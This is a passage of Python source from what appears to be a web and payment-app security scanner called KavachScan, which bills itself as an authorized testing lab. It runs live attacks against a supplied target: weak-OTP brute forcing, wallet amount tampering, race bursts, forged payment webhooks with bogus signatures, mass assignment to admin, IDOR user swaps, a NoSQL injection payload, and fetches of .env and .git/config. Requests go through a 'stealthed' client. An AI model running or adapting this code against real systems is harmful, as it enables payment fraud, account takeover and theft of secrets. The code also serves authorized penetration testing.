                method,
                target,
                headers={**auth_headers, "X-Kavach-Replay-Probe": "1"},
                json=payload,
            )
            second_status = second.status_code
            second_body = _redact_text(second.text, 240)
            second_data = None
            try:
                second_data = second.json()
            except Exception:
                second_data = None
            second_ok = 200 <= second_status < 300
            message = json.dumps(second_data or {}, ensure_ascii=False).lower() + " " + second_body.lower()
            guard_present = second_status in (409, 422, 429) or any(
                marker in message for marker in REPLAY_GUARD_MARKERS
            )
            both_success = (
                200 <= first_status < 300
                and second_ok
                and (_success_markers(second_data) or _has_sensitive_payload(second_data))
            )
        except Exception:
            second_status = 0

    after_result, _ = await _read_balance(client, target, balance_url or before_result.get("url") or "", token)
    after = after_result.get("balance")
    diff = after - before if isinstance(before, (int, float)) and isinstance(after, (int, float)) else None
    credited_again = bool(diff is not None and diff >= max(1.0, original * 0.5))
    vulnerable = bool(
        unauth_accepted
        or (both_success and not guard_present and (credited_again if diff is not None else True))
    )
    curl_headers = unauth_headers
    return _check_result(
        "unauth_replay",
        vulnerable=vulnerable,
        http_status=unauth_status,
        endpoint=target,
        method=method,
        before_balance=before,
        after_balance=after,
        diff_balance=diff,
        raw_request_curl=_curl_request(method, target, curl_headers, payload),
        raw_response_json=unauth_body,
        extra={
            "unauth_status": unauth_status,
            "unauth_accepted": unauth_accepted,
            "replay_first_status": first_status,
            "replay_second_status": second_status,
            "idempotency_guard_present": guard_present,
            "replay_both_success": both_success,
            "credited_again": credited_again,
            "replay_first_body": first_body,
            "replay_second_body": second_body,
        },
    )


async def _otp_weak_check(
    client: httpx.AsyncClient,
    target: str,
    phone: str,
    login_url: str,
    sem: asyncio.Semaphore | None = None,
) -> dict:
    digits = _digits(phone)
    headers = _base_headers("", authorized=True)
    urls = _endpoint_urls(target, LOGIN_PATHS, explicit=login_url)
    body_patterns = (
        {"phone": digits, "otp": "{otp}"},
        {"mobile": digits, "code": "{otp}"},
        {"account": digits, "otp": "{otp}"},
    )
    tested = []
    success = None
    attempts_count = 0
    last_status = 0
    for otp in WEAK_OTPS:
        tested.append(otp)
        for url in urls[:4]:
            for pattern in body_patterns:
                body = {key: (otp if value == "{otp}" else value) for key, value in pattern.items()}
                attempt = await _post_attempt(client, url, body, headers, sem or asyncio.Semaphore(4))
                attempts_count += 1
                last_status = attempt.get("status") or 0
                if _json_like_attempt(attempt):
                    token, _source = _token_from_response(
                        _response_from_attempt(attempt),
                        attempt.get("json"),
                    )
                    if _ok_attempt(attempt) and (token or _success_markers(attempt.get("json"))):
                        success = {
                            "otp": otp,
                            "url": url,
                            "status": last_status,
                            "json": attempt.get("json"),
                            "text": attempt.get("text"),
                            "raw_request_curl": _curl_request("POST", url, headers, body),
                        }
                        break
                    # JSON endpoint already answered: keep the weak-OTP probe
                    # budget bounded instead of trying every body shape.
                    if last_status not in (404, 405):
                        break
            if success:
                break
        if success:
            break
    vulnerable = bool(success)
    return _check_result(
        "otp_weak_backdoor",
        vulnerable=vulnerable,
        http_status=(success or {}).get("status") or last_status,
        endpoint=(success or {}).get("url") or (urls[0] if urls else target),
        method="POST",
        raw_request_curl=(success or {}).get("raw_request_curl") or "",
        raw_response_json=(success or {}).get("text") or "",
        extra={
            "otp_tested": tested,
            "successful_default_otp": (success or {}).get("otp") or "",
            "attempts_count": attempts_count,
            "successful_json": (success or {}).get("json"),
        },
    )


async def _otp_rate_check(
    client: httpx.AsyncClient,
    target: str,
    phone: str,
    login_url: str,
) -> dict:
    digits = _digits(phone)
    headers = _base_headers("", authorized=True)
    urls = _endpoint_urls(target, LOGIN_PATHS, explicit=login_url)
    # Find a JSON verify endpoint first (single wrong-OTP probe per route).
    endpoint = ""
    for url in urls[:6]:
        body = {"phone": digits, "otp": "000000"}
        attempt = await _post_attempt(client, url, body, headers, asyncio.Semaphore(2))
        if _json_like_attempt(attempt):
            endpoint = url
            break
    endpoint = endpoint or (urls[0] if urls else target)
    statuses = []
    bodies = []
    rate_limited = False
    for index in range(5):
        otp = f"99{index:04d}"
        body = {"phone": digits, "otp": otp}
        attempt = await _post_attempt(client, endpoint, body, headers, asyncio.Semaphore(2))
        status = attempt.get("status") or 0
        statuses.append(status)
        text = (attempt.get("text") or "").lower()
        bodies.append(attempt.get("text") or "")
        if status == 429 or status == 423 or any(marker in text for marker in RATE_LIMIT_MARKERS):
            rate_limited = True
            break
    vulnerable = not rate_limited
    return _check_result(
        "otp_rate_limit",
        vulnerable=vulnerable,
        http_status=statuses[-1] if statuses else 0,
        endpoint=endpoint,
        method="POST",
        raw_request_curl=_curl_request(
            "POST", endpoint, headers, {"phone": digits, "otp": "999999"}
        ),
        raw_response_json=(bodies[-1] if bodies else ""),
        extra={
            "statuses": statuses,
            "attempts": len(statuses),
            "rate_limited": rate_limited,
            "lockout_triggered": rate_limited,
        },
    )



# ---------------------------------------------------------------------------
# v5.5.0 - extended practical checks (business logic, parser, authz, config)
# ---------------------------------------------------------------------------
WEBHOOK_PATHS = (
    "/api/payment/webhook",
    "/api/webhook/payment",
    "/api/razorpay/webhook",
    "/api/cashfree/webhook",
    "/api/paytm/callback",
    "/api/payment/callback",
)
LOGOUT_PATHS = (
    "/api/logout",
    "/api/auth/logout",
    "/api/user/logout",
    "/api/v1/logout",
)
MASS_ASSIGN_PATHS = (
    "/api/user/update",
    "/api/profile",
    "/api/user/profile",
    "/api/account/update",
)
SENSITIVE_FILES = (
    ("/.env", ("db_", "app_key=", "secret", "password=")),
    ("/.git/config", ("[core]", "repositoryformatversion")),
    ("/firebase.json", ('"rules"', '"hosting"', '"firestore"')),
    ("/swagger.json", ('"swagger"', '"openapi"')),
    ("/openapi.json", ('"openapi"', '"paths"')),
    ("/docker-compose.yml", ("services:", "image:", "environment:")),
)


def _deep_find(obj, keys: set[str], depth: int = 0) -> dict:
    found: dict = {}
    if depth > 5 or obj is None:
        return found
    if isinstance(obj, dict):
        for key, value in obj.items():
            low = str(key).lower()
            if low in keys and not isinstance(value, (dict, list)):
                found[low] = value
            if isinstance(value, (dict, list)):
                found.update(_deep_find(value, keys, depth + 1))
    elif isinstance(obj, list):
        for item in obj[:20]:
            found.update(_deep_find(item, keys, depth + 1))
    return found


def _first_sensitive_json(attempts: list[dict]):
    for attempt in attempts:
        if not _json_like_attempt(attempt):
            continue
        if 200 <= int(attempt.get("status") or 0) < 300 and _has_sensitive_payload(attempt.get("json")):
            return attempt
    return None


async def _amount_variant_check(
    client: httpx.AsyncClient,
    target: str,
    balance_url: str,
    token: str,
    original: float,
    tampered: float,
    sample_payload: dict | None,
    method: str,
    check_type: str,
) -> dict:
    method = (method or "POST").upper()
    if method not in ("POST", "PUT", "PATCH"):
        method = "POST"
    payload = copy.deepcopy(sample_payload) if isinstance(sample_payload, dict) and sample_payload else {}
    if not payload:
        payload = {"amount": tampered}
    changed = _replace_money_fields(payload, float(original), float(tampered))
    if changed == 0:
        key = _detect_amount_key(json.dumps(payload, ensure_ascii=False)) or "amount"
        payload[key] = tampered
        changed = 1
    headers = _base_headers(token, authorized=True)
    before_result, before_attempts = await _read_balance(client, target, balance_url, token)
    before = before_result.get("balance")
    status = 0
    body_text = ""
    static_html = False
    confirms = False
    data = None
    error = ""
    try:
        resp = await client.request(method, target, headers=headers, json=payload)
        status = int(resp.status_code or 0)
        body_text = _redact_text(resp.text)
        static_html = _is_static_html_without_mutation(resp)
        data = None if static_html else _body_json(resp)
        confirms = False if static_html else _confirms_tampered_amount(resp, float(tampered))
    except Exception as exc:
        error = type(exc).__name__
    after_result, _ = await _read_balance(
        client, target, balance_url or before_result.get("url") or "", token
    )
    after = after_result.get("balance")
    diff = after - before if isinstance(before, (int, float)) and isinstance(after, (int, float)) else None
    vulnerable = False
    if not static_html and 200 <= status < 300:
        if check_type == "negative_amount_tamper":
            vulnerable = bool(confirms or (diff is not None and abs(diff) >= 0.01))
        else:
            vulnerable = bool(confirms or (diff is not None and abs(diff) >= 0.00005))
    return _check_result(
        check_type,
        vulnerable=vulnerable,
        http_status=status,
        endpoint=target,
        method=method,
        before_balance=before,
        after_balance=after,
        diff_balance=diff,
        raw_request_curl=_curl_request(method, target, headers, payload),
        raw_response_json=body_text,
        extra={
            "payload_sent": payload,
            "amount_fields_changed": changed,
            "confirms_tampered_amount": confirms,
            "static_html_endpoint": static_html,
            "main_error": error,
            "balance_url": before_result.get("url") or "",
            "balance_probe_attempts": before_attempts[:8],
            "response_json": data,
        },
    )


async def _race_burst_check(
    client: httpx.AsyncClient,
    target: str,
    balance_url: str,
    token: str,
    original: float,
    sample_payload: dict | None,
    method: str,
    burst: int = 5,
) -> dict:
    method = (method or "POST").upper()
    if method not in ("POST", "PUT", "PATCH"):
        method = "POST"
    payload = copy.deepcopy(sample_payload) if isinstance(sample_payload, dict) and sample_payload else {}
    if not payload:
        payload = {"amount": original}
    if _replace_money_fields(payload, float(original), float(original)) == 0:
        payload.setdefault("amount", original)
    headers = {**_base_headers(token, authorized=True), "X-Kavach-Race-Probe": str(burst)}
    before_result, before_attempts = await _read_balance(client, target, balance_url, token)
    before = before_result.get("balance")

    async def one() -> dict:
        try:
            resp = await client.request(method, target, headers=headers, json=payload)
            static = _is_static_html_without_mutation(resp)
            try:
                data = None if static else resp.json()
            except Exception:
                data = None
            return {
                "status": int(resp.status_code or 0),
                "static_html": static,
                "json_like": data is not None,
                "data": data,
                "body": _redact_text(resp.text, 240),
            }
        except Exception as exc:
            return {"status": 0, "static_html": False, "json_like": False, "data": None, "error": type(exc).__name__}

    results = await asyncio.gather(*(one() for _ in range(max(2, min(burst, 5)))))
    successes = [r for r in results if 200 <= int(r.get("status") or 0) < 300]
    after_result, _ = await _read_balance(
        client, target, balance_url or before_result.get("url") or "", token
    )
    after = after_result.get("balance")
    diff = after - before if isinstance(before, (int, float)) and isinstance(after, (int, float)) else None
    json_successes = [r for r in successes if r.get("json_like")]
    vulnerable = False
    applicable = True
    if diff is not None:
        vulnerable = bool(len(successes) >= 2 and diff >= max(1.0, float(original) * 1.5))
    elif json_successes:
        vulnerable = bool(
            len(json_successes) >= 2
            and any(_success_markers(r.get("data")) or _has_sensitive_payload(r.get("data")) for r in json_successes)
        )
    else:
        applicable = False
    return _check_result(
        "race_condition_burst",
        vulnerable=vulnerable,
        http_status=successes[0]["status"] if successes else (results[0].get("status") or 0),
        endpoint=target,
        method=method,
        before_balance=before,
        after_balance=after,
        diff_balance=diff,
        raw_request_curl=_curl_request(method, target, headers, payload),
        raw_response_json=(json.dumps(results, ensure_ascii=False)[:900] if results else ""),
        extra={
            "burst_size": len(results),
            "success_statuses": [r.get("status") for r in successes],
            "json_successes": len(json_successes),
            "payload_sent": payload,
            "applicable": applicable,
            "reason": "" if applicable else "No balance endpoint or JSON mutation response was observed",
            "balance_url": before_result.get("url") or "",
            "balance_probe_attempts": before_attempts[:8],
        },
    )


async def _webhook_spoof_check(
    client: httpx.AsyncClient,
    target: str,
    balance_url: str,
    token: str,
    tampered: float,
    sample_payload: dict | None,
) -> dict:
    payload = copy.deepcopy(sample_payload) if isinstance(sample_payload, dict) and sample_payload else {}
    payload.update(
        {
            "event": payload.get("event") or "payment.captured",
            "status": payload.get("status") or "captured",
            "payment_status": "captured",
            "amount": tampered,
            "order_amount": tampered,
            "order_id": payload.get("order_id") or "KAVACH-TEST-ORDER",
            "id": payload.get("id") or "pay_KAVACHTEST",
        }
    )
    headers = {
        "User-Agent": "KavachScan-Authorized-Practical-Lab/5.5.0",
        "Content-Type": "application/json",
        "Accept": "application/json, text/plain, */*",
        "X-Kavach-Authorized-Test": "true",
    }
    origin = _origin(target)
    target_path = urlparse(normalize_url(target)).path.lower()
    urls: list[str] = []
    if any(key in target_path for key in ("webhook", "callback", "payment", "razorpay", "cashfree", "paytm")):
        urls.append(normalize_url(target))
    for path in WEBHOOK_PATHS:
        candidate = f"{origin}{path}"
        if candidate.rstrip("/") not in {u.rstrip("/") for u in urls}:
            urls.append(candidate)
    urls = urls[:4]
    before_result, before_attempts = await _read_balance(client, target, balance_url, token)
    before = before_result.get("balance")
    attempts: list[dict] = []
    for url in urls:
        for signature_mode in ("none", "bogus"):
            probe_headers = dict(headers)
            if signature_mode == "bogus":
                probe_headers["X-Razorpay-Signature"] = "deadbeef" * 8
                probe_headers["X-Webhook-Signature"] = "deadbeef" * 8
            try:
                resp = await client.post(url, headers=probe_headers, json=payload)
                static = _is_static_html_without_mutation(resp)
                try:
                    data = None if static else resp.json()
                except Exception:
                    data = None
                attempts.append(
                    {
                        "url": url,
                        "signature_mode": signature_mode,
                        "status": int(resp.status_code or 0),
                        "static_html": static,
                        "json_like": data is not None,
                        "data": data,
                        "body": _redact_text(resp.text, 240),
                    }
                )
            except Exception as exc:
                attempts.append(
                    {
                        "url": url,
                        "signature_mode": signature_mode,
                        "status": 0,
                        "static_html": False,
                        "json_like": False,
                        "error": type(exc).__name__,
                    }
                )
    after_result, _ = await _read_balance(
        client, target, balance_url or before_result.get("url") or "", token
    )
    after = after_result.get("balance")
    diff = after - before if isinstance(before, (int, float)) and isinstance(after, (int, float)) else None
    accepted = [
        a for a in attempts
        if 200 <= int(a.get("status") or 0) < 300
        and a.get("json_like")
        and (_success_markers(a.get("data")) or _has_sensitive_payload(a.get("data")))
        and not a.get("static_html")
    ]
    vulnerable = bool(accepted or (diff is not None and diff >= 1.0))
    only_missing = attempts and all(int(a.get("status") or 0) in (404, 405) for a in attempts)
    winner = accepted[0] if accepted else (attempts[0] if attempts else {})
    return _check_result(
        "webhook_signature_spoof",
        vulnerable=vulnerable,
        http_status=winner.get("status") or 0,
        endpoint=winner.get("url") or target,
        method="POST",
        before_balance=before,
        after_balance=after,
        diff_balance=diff,
        raw_request_curl=_curl_request("POST", winner.get("url") or target, headers, payload),
        raw_response_json=(winner.get("body") or ""),
        extra={
            "applicable": not only_missing,
            "reason": "No payment webhook route responded (404/405)" if only_missing else "",
            "probes": [
                {k: a.get(k) for k in ("url", "signature_mode", "status", "json_like", "static_html", "error")}
                for a in attempts[:8]
            ],
            "accepted_without_valid_signature": len(accepted),
            "balance_url": before_result.get("url") or "",
            "balance_probe_attempts": before_attempts[:8],
            "payload_sent": payload,
        },
    )


async def _param_pollution_check(
    client: httpx.AsyncClient,
    target: str,
    balance_url: str,
    token: str,
    tampered: float,
    method: str,
) -> dict:
    method = (method or "POST").upper()
    if method not in ("POST", "PUT", "PATCH"):
        method = "POST"
    form_headers = {
        "User-Agent": "KavachScan-Authorized-Practical-Lab/5.5.0",
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept": "application/json, text/plain, */*",
        "X-Kavach-Authorized-Test": "true",
        **_base_headers(token, authorized=True),
    }
    json_headers = {**_base_headers(token, authorized=True), "X-Kavach-HPP-Probe": "1"}
    before_result, before_attempts = await _read_balance(client, target, balance_url, token)
    before = before_result.get("balance")
    probes: list[dict] = []

    async def record(label: str, coro):
        try:
            resp = await coro
            static = _is_static_html_without_mutation(resp)
            try:
                data = None if static else resp.json()
            except Exception:
                data = None
            probes.append(
                {
                    "label": label,
                    "status": int(resp.status_code or 0),
                    "static_html": static,
                    "json_like": data is not None,
                    "data": data,
                    "body": _redact_text(resp.text, 300),
                    "confirms": False if static else _confirms_tampered_amount(resp, float(tampered)),
                }
            )
        except Exception as exc:
            probes.append({"label": label, "status": 0, "json_like": False, "error": type(exc).__name__})

    await record(
        "form_duplicate_amount",
        client.request(method, target, headers=form_headers, content=b"amount=10&amount=500&price=10&price=500"),
    )
    await record(
        "json_type_confusion",
        client.request(
            method,
            target,
            headers=json_headers,
            json={"amount": {"$ne": 0}, "price": {"$gt": 0}, "balance": {"$gt": 0}},
        ),
    )
    after_result, _ = await _read_balance(
        client, target, balance_url or before_result.get("url") or "", token
    )
    after = after_result.get("balance")
    diff = after - before if isinstance(before, (int, float)) and isinstance(after, (int, float)) else None
    accepted = [
        p for p in probes
        if 200 <= int(p.get("status") or 0) < 300
        and p.get("json_like")
        and not p.get("static_html")
        and (p.get("confirms") or _success_markers(p.get("data")) or _has_sensitive_payload(p.get("data")))
    ]
    vulnerable = bool(accepted or (diff is not None and abs(diff) >= 1.0))
    only_missing = probes and all(int(p.get("status") or 0) in (404, 405) for p in probes)
    winner = accepted[0] if accepted else (probes[0] if probes else {})
    return _check_result(
        "http_param_pollution",
        vulnerable=vulnerable,
        http_status=winner.get("status") or 0,
        endpoint=target,
        method=method,
        before_balance=before,
        after_balance=after,
        diff_balance=diff,
        raw_request_curl=_curl_request(
            method, target, form_headers, "amount=10&amount=500&price=10&price=500"
        ),
        raw_response_json=(winner.get("body") or ""),
        extra={
            "applicable": not only_missing,
            "reason": "Endpoint did not accept form/JSON probes (404/405)" if only_missing else "",
            "probes": [
                {k: p.get(k) for k in ("label", "status", "json_like", "static_html", "confirms", "error")}
                for p in probes
            ],
            "accepted_confusion_probes": len(accepted),
            "balance_url": before_result.get("url") or "",
            "balance_probe_attempts": before_attempts[:8],
        },
    )


async def _mass_assignment_check(
    client: httpx.AsyncClient,
    target: str,
    token: str,
    method: str,
) -> dict:
    base_method = (method or "POST").upper()
    if base_method not in ("POST", "PUT", "PATCH"):
        base_method = "POST"
    payload = {
        "role": "admin",
        "is_admin": True,
        "admin": True,
        "is_vip": True,
        "vip": True,
        "balance": 50000,
        "wallet_balance": 50000,
        "name": "Kavach Authorized Test",
    }
    headers = {**_base_headers(token, authorized=True), "X-Kavach-MassAssign-Probe": "1"}
    urls = _endpoint_urls(target, MASS_ASSIGN_PATHS)[:4]
    attempts: list[dict] = []
    escalated: list[dict] = []
    stop = False
    for url in urls:
        if stop:
            break
        for http_method in (base_method, "PATCH" if base_method != "PATCH" else "PUT"):
            try:
                resp = await client.request(http_method, url, headers=headers, json=payload)
                static = _is_static_html_without_mutation(resp)
                try:
                    data = None if static else resp.json()
                except Exception:
                    data = None
                attempt = {
                    "url": url,
                    "method": http_method,
                    "status": int(resp.status_code or 0),
                    "static_html": static,
                    "json_like": data is not None,
                    "data": data,
                    "body": _redact_text(resp.text, 300),
                }
                attempts.append(attempt)
            except Exception as exc:
                attempts.append({"url": url, "method": http_method, "status": 0, "error": type(exc).__name__})
                continue
            data = attempt.get("data")
            if not attempt.get("json_like") or not (200 <= int(attempt.get("status") or 0) < 300):
                continue
            found = _deep_find(data, {"role", "is_admin", "admin", "is_vip", "vip", "balance", "wallet_balance"})
            role = str(found.get("role") or "").lower()
            vip = found.get("is_vip") is True or found.get("vip") is True or found.get("is_admin") is True or found.get("admin") is True
            balance = _coerce_number(found.get("balance") or found.get("wallet_balance"))
            if role == "admin" or vip or (isinstance(balance, (int, float)) and balance >= 50000):
                escalated.append(
                    {
                        "url": attempt.get("url"),
                        "method": attempt.get("method"),
                        "status": attempt.get("status"),
                        "matched_keys": found,
                    }
                )
                stop = True
                break
    winner = escalated[0] if escalated else (attempts[0] if attempts else {})
    only_missing = attempts and all(int(a.get("status") or 0) in (404, 405) for a in attempts)
    return _check_result(
        "mass_assignment_admin",
        vulnerable=bool(escalated),
        http_status=winner.get("status") or 0,
        endpoint=winner.get("url") or target,
        method=winner.get("method") or base_method,
        raw_request_curl=_curl_request(
            winner.get("method") or base_method, winner.get("url") or target, headers, payload
        ),
        raw_response_json=(winner.get("body") or ""),
        extra={
            "applicable": not only_missing,
            "reason": "No profile/update route responded (404/405)" if only_missing else "",
            "escalated_responses": escalated,
            "probes": [
                {k: a.get(k) for k in ("url", "method", "status", "json_like", "static_html", "error")}
                for a in attempts[:8]
            ],
            "payload_sent": payload,
        },
    )


async def _idor_check(
    client: httpx.AsyncClient,
    target: str,
    balance_url: str,
    token: str,
) -> dict:
    urls = _endpoint_urls(target, PROFILE_PATHS)[:4]
    headers = _base_headers(token, authorized=True)
    baseline_attempt = None
    baseline_id = ""
    baseline_url = ""
    for url in urls:
        try:
            resp = await client.get(url, headers=headers)
        except Exception:
            continue
        if _is_static_html_without_mutation(resp):
            continue
        try:
            data = resp.json()
        except Exception:
            continue
        if 200 <= resp.status_code < 300 and isinstance(data, dict) and _has_sensitive_payload(data):
            baseline_attempt = data
            baseline_url = url
            ids = _deep_find(data, {"id", "user_id", "uid", "account_id"})
            baseline_id = str(next(iter(ids.values()), "") or "")
            break
    if not baseline_attempt:
        return _check_result(
            "idor_user_swap",
            vulnerable=False,
            endpoint=balance_url or target,
            method="GET",
            extra={
                "applicable": False,
                "reason": "No authenticated JSON profile route was found for the IDOR baseline",
            },
        )
    numeric = 0
    try:
        numeric = int(float(baseline_id))
    except Exception:
        numeric = 0
    candidates = [1, 2]
    if numeric > 1:
        candidates = [numeric - 1, numeric + 1]
    attempts: list[dict] = []
    for uid in candidates:
        try:
            resp = await client.get(baseline_url, headers=headers, params={"user_id": uid})
        except Exception as exc:
            attempts.append({"user_id": uid, "status": 0, "error": type(exc).__name__})
            continue
        static = _is_static_html_without_mutation(resp)
        try:
            data = None if static else resp.json()
        except Exception:
            data = None
        ids = _deep_find(data, {"id", "user_id", "uid", "account_id"}) if isinstance(data, dict) else {}
        returned_id = str(next(iter(ids.values()), "") or "")
        attempts.append(
            {
                "user_id": uid,
                "status": int(resp.status_code or 0),
                "json_like": data is not None,
                "static_html": static,
                "returned_id": returned_id,
                "sensitive": bool(_has_sensitive_payload(data)) if data is not None else False,
                "body": _redact_text(resp.text, 300),
                "data": data,
            }
        )
    vulnerable = any(
        a.get("sensitive")
        and str(a.get("returned_id")) == str(a.get("user_id"))
        and str(a.get("returned_id")) != str(baseline_id)
        for a in attempts
    )
    winner = next(
        (a for a in attempts if a.get("sensitive") and str(a.get("returned_id")) == str(a.get("user_id"))),
        (attempts[0] if attempts else {}),
    )
    return _check_result(
        "idor_user_swap",
        vulnerable=vulnerable,
        http_status=winner.get("status") or 0,
        endpoint=baseline_url,
        method="GET",
        raw_request_curl=_curl_request(
            "GET",
            f"{baseline_url}?user_id={winner.get('user_id') or candidates[0]}",
            headers,
            None,
        ),
        raw_response_json=(winner.get("body") or ""),
        extra={
            "applicable": True,
            "baseline_identity": baseline_id,
            "baseline_url": baseline_url,
            "candidate_ids": candidates,
            "probes": [
                {k: a.get(k) for k in ("user_id", "status", "json_like", "returned_id", "sensitive", "error")}
                for a in attempts
            ],
        },
    )


async def _refresh_reuse_check(
    client: httpx.AsyncClient,
    target: str,
    token: str,
) -> dict:
    token = _clean_token(token)
    headers = _base_headers(token, authorized=True)
    logout_status = 0
    logout_url = ""
    logout_json = False
    for url in _endpoint_urls(target, LOGOUT_PATHS)[:4]:
        try:
            resp = await client.post(url, headers=headers, json={})
        except Exception:
            continue
        logout_status = int(resp.status_code or 0)
        try:
            _ = resp.json()
            logout_json = not _is_static_html_without_mutation(resp)
        except Exception:
            logout_json = False
        if logout_json:
            logout_url = url
            break
    if not logout_json:
        return _check_result(
            "refresh_token_reuse",
            vulnerable=False,
            endpoint=logout_url or target,
            method="POST",
            extra={
                "applicable": False,
                "reason": "No JSON logout endpoint was discovered on this target",
            },
        )
    profile_url = ""
    replay_status = 0
    replay_body = ""
    replay_sensitive = False
    for url in _endpoint_urls(target, PROFILE_PATHS)[:5]:
        try:
            resp = await client.get(url, headers=headers)
        except Exception:
            continue
        if _is_static_html_without_mutation(resp):
            continue
        try:
            data = resp.json()
        except Exception:
            continue
        if 200 <= resp.status_code < 300 and isinstance(data, dict) and _has_sensitive_payload(data):
            profile_url, replay_status = url, int(resp.status_code or 0)
            replay_body = _redact_text(resp.text, 300)
            replay_sensitive = True
            break
    return _check_result(
        "refresh_token_reuse",
        vulnerable=replay_sensitive,
        http_status=logout_status,
        endpoint=logout_url,
        method="POST",
        raw_request_curl=_curl_request("POST", logout_url, headers, {}),
        raw_response_json=replay_body,
        extra={
            "applicable": True,
            "logout_url": logout_url,
            "logout_status": logout_status,
            "post_logout_profile_status": replay_status,
            "post_logout_profile_url": profile_url,
            "post_logout_data_accessible": replay_sensitive,
        },
    )


async def _cors_check(
    client: httpx.AsyncClient,
    target: str,
    balance_url: str,
) -> dict:
    url = balance_url or target
    evil = "https://evil.com"
    attempts: list[dict] = []
    for http_method in ("GET", "OPTIONS"):
        headers = {
            "Origin": evil,
            "Access-Control-Request-Method": "POST",
            "Access-Control-Request-Headers": "authorization,content-type",
            "User-Agent": "KavachScan-Authorized-Practical-Lab/5.5.0",
        }
        try:
            resp = await client.request(http_method, url, headers=headers)
        except Exception as exc:
            attempts.append({"method": http_method, "status": 0, "error": type(exc).__name__})
            continue
        headers_low = {str(k).lower(): str(v) for k, v in resp.headers.items()}
        acao = headers_low.get("access-control-allow-origin", "")
        acac = headers_low.get("access-control-allow-credentials", "")
        attempts.append(
            {
                "method": http_method,
                "status": int(resp.status_code or 0),
                "acao": acao,
                "acac": acac,
                "reflects_evil": acao.strip().lower() == evil,
                "wildcard": acao.strip() == "*",
                "credentials": acac.strip().lower() == "true",
            }
        )
    vulnerable_probe = next(
        (a for a in attempts if a.get("reflects_evil") and a.get("credentials")),
        None,
    )
    winner = vulnerable_probe or (attempts[0] if attempts else {})
    return _check_result(
        "cors_credential_leak",
        vulnerable=bool(vulnerable_probe),
        http_status=winner.get("status") or 0,
        endpoint=url,
        method=winner.get("method") or "GET",
        raw_request_curl=_curl_request(
            winner.get("method") or "GET",
            url,
            {"Origin": evil, "Access-Control-Request-Method": "POST"},
            None,
        ),
        raw_response_json=json.dumps(
            {k: winner.get(k) for k in ("acao", "acac", "reflects_evil", "credentials")},
            ensure_ascii=False,
        ),
        extra={
            "applicable": True,
            "evil_origin": evil,
            "probes": attempts,
            "credential_reflection": bool(vulnerable_probe),
        },
    )


async def _sensitive_files_check(
    client: httpx.AsyncClient,
    target: str,
) -> dict:
    origin = _origin(target)
    hits: list[dict] = []
    attempts: list[dict] = []
    for path, markers in SENSITIVE_FILES:
        url = f"{origin}{path}"
        try:
            resp = await client.get(
                url,
                headers={
                    "User-Agent": "KavachScan-Authorized-Practical-Lab/5.5.0",
                    "Accept": "*/*",
                },
            )
        except Exception as exc:
            attempts.append({"path": path, "status": 0, "error": type(exc).__name__})
            continue
        body = (resp.text or "")[:6000]
        low = body.lower()
        content_type = (resp.headers.get("content-type") or "").lower()
        is_html = "text/html" in content_type or low.lstrip().startswith("<!doctype html") or low.lstrip().startswith("<html")
        matched = [m for m in markers if m in low] if not is_html else []
        attempts.append(
            {
                "path": path,
                "status": int(resp.status_code or 0),
                "content_type": content_type[:60],
                "size": len(body),
                "markers": matched,
            }
        )
        if 200 <= resp.status_code < 300 and matched and not is_html:
            hits.append(
                {
                    "path": path,
                    "url": url,
                    "status": int(resp.status_code or 0),
                    "markers": matched,
                    "preview": _redact_text(body, 240),
                }
            )
    winner = hits[0] if hits else (attempts[0] if attempts else {})
    return _check_result(
        "sensitive_file_exposure",
        vulnerable=bool(hits),
        http_status=winner.get("status") or 0,
        endpoint=winner.get("url") or f"{origin}/.env",
        method="GET",
        raw_request_curl=_curl_request(
            "GET", winner.get("url") or f"{origin}/.env", {"Accept": "*/*"}, None
        ),
        raw_response_json=(winner.get("preview") or ""),
        extra={
            "applicable": True,
            "exposed_files": hits,
            "probes": attempts,
        },
    )


async def run_practical_check(
    check_type: str,
    target_url: str = "",
    balance_check_url: str = "",
    login_url: str = "",
    auth_token: str = "",
    test_phone: str = "",
    test_otp: str = "",
    original_amount: float = 10,
    tampered_amount: float = 500,
    sample_payload: dict | None = None,
    method: str = "POST",
) -> dict:
    check = (check_type or "").strip()
    if check not in PRACTICAL_CHECK_TYPES:
        raise ValueError(f"Unsupported check_type: {check}")
    target = _assert_public(target_url, "target_url")
    if balance_check_url.strip():
        _assert_public(balance_check_url, "balance_check_url")
    if login_url.strip():
        _assert_public(login_url, "login_url")
    token = _clean_token(auth_token)
    if check in ("otp_response_leak", "otp_weak_backdoor", "otp_rate_limit"):
        if len(_digits(test_phone)) < 6:
            raise ValueError("A valid authorized test phone number is required for OTP checks")
    timeout = httpx.Timeout(18.0, connect=6.0)
    async with create_stealthed_async_client(timeout=timeout, follow_redirects=False) as client:
        if check == "wallet_amount_tamper":
            return await _wallet_check(
                client, target, balance_check_url, token,
                float(original_amount), float(tampered_amount), sample_payload, method,
            )
        if check in ("negative_amount_tamper", "float_precision_tamper"):
            amount = -abs(float(tampered_amount)) if check == "negative_amount_tamper" else 0.0001
            return await _amount_variant_check(
                client, target, balance_check_url, token,
                float(original_amount), amount, sample_payload, method, check,
            )
        if check == "race_condition_burst":
            return await _race_burst_check(
                client, target, balance_check_url, token,
                float(original_amount), sample_payload, method,
            )
        if check == "webhook_signature_spoof":
            return await _webhook_spoof_check(
                client, target, balance_check_url, token,
                float(tampered_amount), sample_payload,
            )
        if check == "http_param_pollution":
            return await _param_pollution_check(
                client, target, balance_check_url, token,
                float(tampered_amount), method,
            )
        if check == "mass_assignment_admin":
            return await _mass_assignment_check(client, target, token, method)
        if check == "idor_user_swap":
            return await _idor_check(client, target, balance_check_url, token)
        if check == "refresh_token_reuse":
            return await _refresh_reuse_check(client, target, token)
        if check == "cors_credential_leak":
            return await _cors_check(client, target, balance_check_url)
        if check == "sensitive_file_exposure":
            return await _sensitive_files_check(client, target)
        if check == "otp_response_leak":
            send = await _send_otp_core(client, target, test_phone, token)
            leaked = bool(send.get("otp_leaked_in_response"))
            return _check_result(
                "otp_response_leak",
                vulnerable=leaked,
                http_status=send.get("http_status") or 0,
                endpoint=send.get("endpoint_used") or target,
                method="POST",
                raw_request_curl=send.get("raw_request_curl") or "",
                raw_response_json=send.get("raw_response_json") or "",
                extra={
                    "otp_leaked_in_response": leaked,
                    "leaked_otp_field": send.get("leaked_otp_field") or "",
                    "leaked_otp_value": send.get("leaked_otp_value") or "",
                    "send_otp_result": send,
                },
            )
        if check == "otp_weak_backdoor":
            return await _otp_weak_check(client, target, test_phone, login_url)
        if check == "otp_rate_limit":
            return await _otp_rate_check(client, target, test_phone, login_url)
